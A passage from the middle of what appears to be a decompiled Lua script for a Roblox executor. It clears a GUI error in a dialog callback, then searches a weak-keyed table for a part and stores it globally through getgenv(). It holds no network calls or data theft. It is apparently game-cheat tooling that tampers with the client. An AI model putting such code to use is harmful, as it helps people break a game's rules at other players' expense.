                                Primary = false,
                                Callback = function()
                                    game:GetService('GuiService'):ClearError()
                                end,
                            },
                        })
                    end
                end)
            end)

            return
        end
        if type(v15) == 'table' and rawget(v15, '__mode') == 'kvs' then
            local v384, v385, v386 = pairs(v15)

            while true do
                local v387

                v386, v387 = v384(v385, v386)

                if v386 == nil then
                    break
                end
                if v387 == _Part then
                    getgenv().InstanceList = v15

                    break
                end
            end
        end
    end
end)

if not v388 or v389 ~= nil then
    print(v389)
end
